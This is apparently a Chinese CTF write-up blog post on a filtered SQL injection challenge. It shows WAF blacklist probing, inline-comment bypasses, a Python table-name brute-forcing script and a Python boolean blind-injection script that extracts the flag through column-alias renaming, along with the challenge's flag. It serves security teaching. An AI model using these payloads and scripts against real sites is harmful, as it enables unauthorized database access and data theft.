---
title: 丹特丽安の书架（加护）—— 无列名注入与黑名单边界测绘
categories:
  - CTF
  - Geek2026
tags:
  - SQL注入
  - 盲注
  - 无列名注入
  - WAF绕过
description: 加强版书架题：information_schema 被拦、多语句被禁，改用系统库替代 + 表名爆破 + 无列名注入 + 无字符盲注脚本拿 flag。
abbrlink: fd95be3e
date: 2026-12-17 22:55:00
updated: 2026-12-17 22:55:00
---

## 题目概述

这是"丹特丽安の书架"的加护版，过滤更严：

- `information_schema` 被拦截
- 多语句被禁用
- `like binary` 组合也会被拦

| 项目 | 内容 |
| --- | --- |
| 考点 | 黑名单边界测绘、系统库替代、表名爆破、无列名注入 |
| 关键技巧 | 子查询重命名列别名 |
| Flag | `SYC{a496d0a0-ebfe-415a-8dbd-8846e5feb269}` |

<!-- more -->

## 第一步：确认基础注入

`' ` 做闭合符，拼接 `and '1'='1' #` 成功。`substr` 依旧被禁，`like` 模糊匹配可用，`select database()` 被拦，内联注释代替空格后绕过。

## 第二步：测绘黑名单边界

这步是本题最精彩的地方。用**字面量匹配去探测黑名单**：

```
1' and "information_schema" like'%'#
```

返回 **MISS**；改动一个字母则返回 **HIT**。说明用字面量做布尔探针是有效的，可以逐个词探测哪些被拦。

探测结果：**只有 `information_schema` 被拦**。

尝试的绕过方式：

- 大小写绕过 ❌
- 内联注释 ❌
- 字符串拼接 ⚠️ 部分有效

> 内联注释代替空格进行字符串拼接，确实绕过了对**字面量**的拦截。但在查询语句中必须直接给出字符串本身，不能给一个"经过计算得到结果"的语句。要实现后者需要**动态 SQL**（把 SQL 语句本身当字符串拼出来再交给数据库二次解析，类似 SSTI 里的 `{%set%}`），但这里禁用了多语句。

## 第三步：换系统库

既然 `information_schema` 用不了，尝试替代：

```sql
mysql.innodb_table_stats
sys.schema_table_statistics
```

**全部无权限查询**。这条路断了。

## 第四步：爆破表名

如果这是完全没有信息的题，我们根本不知道表名，只能**用常见表名去爆破**：

```python
import requests
import urllib3
urllib3.disable_warnings()

url = "https://80-b67827da-50c7-40b3-98b2-45f395ccf90b.challenge.ctfplus.cn/"
params = 'id'

def req(payload):
    return requests.get(url, params={params: payload}, timeout=5, verify=False).text

def is_true(payload):
    return 'content="HIT"' in req(payload)

wordlist = """
security users emails uagents referers flag flags ctf ctfplus syclover
books book library catalog catalogue shelf shelves volumes archive archives
collection notes note data info secret secrets admin member members
user account accounts article articles news message messages comment comments
test demo sample web challenge target key answer result score
dantalian mystica bibliotheca geek 2026 syclover2026 geek2026
book_flag flag_table user_flag admin_flag secret_flag hidden_flag
""".split()

for word in wordlist:
    payload = f"1' and (select/**/count(*)/**/from/**/syclover.{word})>=0#"
    if is_true(payload):
        print(word)
```

跑出表名 **security**。

## 第五步：无列名注入

不知道列名怎么办？MySQL 允许把子查询当成临时表，并按位置重新给列取别名：

```sql
locate(0x7b, (
    select e
    from (select * from security) t(a,b,c,d,e)
    limit 5,1
)) > 0
```

这里 `(select * from security) t(a,b,c,d,e)` 把原表的列重命名为 a~e，就可以直接用 `e` 引用第 5 列，不需要知道真实列名。

`locate(0x7b, ...)` 是找 `{` 的位置——flag 格式 `SYC{...}` 里的 `{` 是 ASCII 0x7b，用它可以定位哪一行含 flag。

当然也可以直接猜在第 6 行（因为没有这本书），确定后爆破即可。

## 第六步：盲注脚本

`like binary` 组合会被拦，规避方法：不在后面转 binary 而是前面转，或换 `ascii` / `ord` 函数，或内联注释绕过。

```python
import requests
import string
import urllib3
urllib3.disable_warnings()

url = "https://80-b67827da-50c7-40b3-98b2-45f395ccf90b.challenge.ctfplus.cn/"
param = "id"

def req(payload):
    return requests.get(url, params={param: payload}, timeout=5, verify=False).text

def is_true(payload):
    return 'content="HIT"' in req(payload)

def esc(s):
    return s.replace("!", "!!").replace("_", "!_").replace("%", "!%")

name = ""
chars = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&*()-+{}"

while True:
    for c in chars:
        pattern = esc(name + c) + "%"
        payload = (
            f"1' and (select/**/e/**/from(select/**/*/**/from/**/security)"
            f"t(a,b,c,d,e)limit/**/5,1) like/**/binary '{pattern}' escape '!'#"
        )
        if is_true(payload):
            name += c
            print("[+]", name)
            break
    else:
        break
print(name)
```

成功拿到 flag：

![盲注拿到 flag](01-blind-sqli-flag.png)

## 复盘

1. **黑名单测绘可以用字面量做布尔探针**，比盲试 payload 高效得多
2. **`information_schema` 被拦时**，先试系统库替代，再试表名爆破
3. **无列名注入靠子查询重命名列别名** `t(a,b,c,d,e)`，这是通用手法
4. **用 flag 格式里的固定字符 `{` 定位行**，比逐行猜快
5. **WAF 拦的是组合而非单词时**，换函数、换位置、内联注释三板斧
